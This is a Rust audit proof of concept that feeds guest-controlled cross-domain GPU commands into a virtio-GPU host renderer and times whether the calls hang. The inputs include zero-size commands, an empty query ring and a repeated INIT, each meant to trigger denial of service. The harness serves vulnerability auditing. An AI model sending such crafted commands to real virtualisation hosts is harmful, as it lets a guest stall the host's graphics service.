// audit PoC: cross-domain command streams a guest can send with
// VIRTIO_GPU_CMD_SUBMIT_3D, run through the server's own Renderer
// (rutabaga_gfx pinned by the server's Cargo.lock). The renderer stays on the
// main thread; a watchdog thread reports and exits if a call does not return
// within 5 s. Modes: control | poll0 | reqs0 | emptyring | reinit
use std::{
    io::Read,
    os::unix::net::{UnixListener, UnixStream},
    sync::mpsc,
    thread,
    time::{Duration, Instant},
};

use qubes_virtgpu_host::{renderer::Renderer, GpuConfigBuilder};
use vhost::vhost_user::Backend;
use vhost_user_backend::{VringRwLock, VringT};
use vm_memory::{GuestAddress, GuestMemoryAtomic, GuestMemoryMmap};

const CAPSET_CROSS_DOMAIN: u32 = 5;
const BLOB_MEM_GUEST: u32 = 1;
const BLOB_FLAG_USE_MAPPABLE: u32 = 1;
const DRM_FORMAT_ARGB8888: u32 = 0x3432_5241;
const WATCHDOG: Duration = Duration::from_secs(5);

fn cmd(kind: u8, size: u16, body: &[u32]) -> Vec<u8> {
    let s = size.to_le_bytes();
    let mut v = vec![kind, 0, s[0], s[1], 0, 0, 0, 0];
    for w in body {
        v.extend_from_slice(&w.to_le_bytes());
    }
    v
}

fn cpu_seconds() -> f64 {
    let mut ru: libc::rusage = unsafe { std::mem::zeroed() };
    unsafe { libc::getrusage(libc::RUSAGE_SELF, &mut ru) };
    (ru.ru_utime.tv_sec + ru.ru_stime.tv_sec) as f64
        + (ru.ru_utime.tv_usec + ru.ru_stime.tv_usec) as f64 / 1e6
}

fn rss_kib() -> u64 {
    std::fs::read_to_string("/proc/self/status")
        .unwrap()
        .lines()
        .find(|l| l.starts_with("VmRSS:"))
        .and_then(|l| l.split_whitespace().nth(1))
        .and_then(|v| v.parse().ok())
        .unwrap_or(0)
}

fn setup(ring_entries: Vec<(GuestAddress, usize)>) -> Renderer {
    setup_with_init(ring_entries, [1, 0, 0])
}

fn fake_compositor() {
    let dir = format!("<work>/tmp/reinit-{}", std::process::id());
    std::fs::create_dir_all(&dir).unwrap();
    std::env::set_var("XDG_RUNTIME_DIR", &dir);
    std::env::set_var("WAYLAND_DISPLAY", "wayland-0");
    let listener = UnixListener::bind(format!("{dir}/wayland-0")).unwrap();
    thread::spawn(move || {
        for conn in listener.incoming() {
            let Ok(mut conn) = conn else { continue };
            thread::spawn(move || {
                let mut sink = [0u8; 4096];
                while matches!(conn.read(&mut sink), Ok(n) if n > 0) {}
            });
        }
    });
}

fn setup_with_init(ring_entries: Vec<(GuestAddress, usize)>, init_body: [u32; 3]) -> Renderer {
    let mem = GuestMemoryMmap::<()>::from_ranges(&[(GuestAddress(0), 1 << 20)]).unwrap();
    let vring = VringRwLock::new(GuestMemoryAtomic::new(mem.clone()), 256).unwrap();
    let (sock, peer) = UnixStream::pair().unwrap();
    std::mem::forget(peer);
    let config = GpuConfigBuilder::default().build().unwrap();
    let mut r = Renderer::new(&vring, &config, Backend::from_stream(sock));
    r.create_context(1, CAPSET_CROSS_DOMAIN, Some("exp-u35")).unwrap();
    r.resource_create_blob(0, 1, 0, 4096, BLOB_MEM_GUEST, BLOB_FLAG_USE_MAPPABLE, ring_entries, &mem)
        .unwrap();
    r.context_attach_resource(1, 1).unwrap();
    let mut init = cmd(1, 36, &init_body);
    init.resize(36, 0);
    r.submit_command(1, &mut init, &[]).unwrap();
    r
}

fn watchdog(label: &'static str) -> mpsc::Sender<()> {
    let (tx, rx) = mpsc::channel::<()>();
    let cpu0 = cpu_seconds();
    let rss0 = rss_kib();
    thread::spawn(move || {
        if rx.recv_timeout(WATCHDOG).is_err() {
            println!(
                "RESULT {label}: call still running after {}s; process CPU +{:.2}s; RSS {} KiB -> {} KiB",
                WATCHDOG.as_secs(),
                cpu_seconds() - cpu0,
                rss0,
                rss_kib()
            );
            std::process::exit(0);
        }
    });
    tx
}

fn run_bounded(mut r: Renderer, mut stream: Vec<u8>, label: &'static str) {
    let t0 = Instant::now();
    let done = watchdog(label);
    let res = r.submit_command(1, &mut stream, &[]);
    let _ = done.send(());
    println!(
        "RESULT {label}: submit returned after {:.3}s: {:?}",
        t0.elapsed().as_secs_f64(),
        res.map(|_| ()).map_err(|e| format!("{e:?}"))
    );
}

fn main() {
    let mode = std::env::args().nth(1).unwrap_or_default();
    let ring = vec![(GuestAddress(0x1000), 4096)];
    match mode.as_str() {
        "control" => run_bounded(setup(ring), cmd(2, 24, &[64, 64, DRM_FORMAT_ARGB8888, 0]),
            "control: GET_IMAGE_REQUIREMENTS cmd_size=24"),
        "poll0" => run_bounded(setup(ring), cmd(3, 0, &[]), "POLL with cmd_size=0"),
        "reqs0" => run_bounded(setup(ring), cmd(2, 0, &[64, 64, DRM_FORMAT_ARGB8888, 0]),
            "GET_IMAGE_REQUIREMENTS with cmd_size=0"),
        "emptyring" => run_bounded(setup(Vec::new()), cmd(2, 24, &[64, 64, DRM_FORMAT_ARGB8888, 0]),
            "query ring blob created with zero memory entries"),
        "reinit" => {
            fake_compositor();
            let mut r = setup_with_init(ring, [1, 1, 1]);
            println!("first CROSS_DOMAIN_CMD_INIT opened a Wayland channel (worker thread running)");
            let mut init = cmd(1, 36, &[1, 0, 0]);
            init.resize(36, 0);
            let second = r.submit_command(1, &mut init, &[]);
            println!("second CROSS_DOMAIN_CMD_INIT on the same context: {:?}", second.map(|_| ()).map_err(|e| format!("{e:?}")));
            let t0 = Instant::now();
            let done = watchdog("reinit: CTX_DESTROY after a second INIT");
            let res = r.destroy_context(1);
            let _ = done.send(());
            println!("RESULT reinit: destroy_context returned after {:.3}s: {:?}",
                t0.elapsed().as_secs_f64(), res.map(|_| ()).map_err(|e| format!("{e:?}")));
        }
        _ => eprintln!("usage: xdomain control|poll0|reqs0|emptyring|reinit"),
    }
}
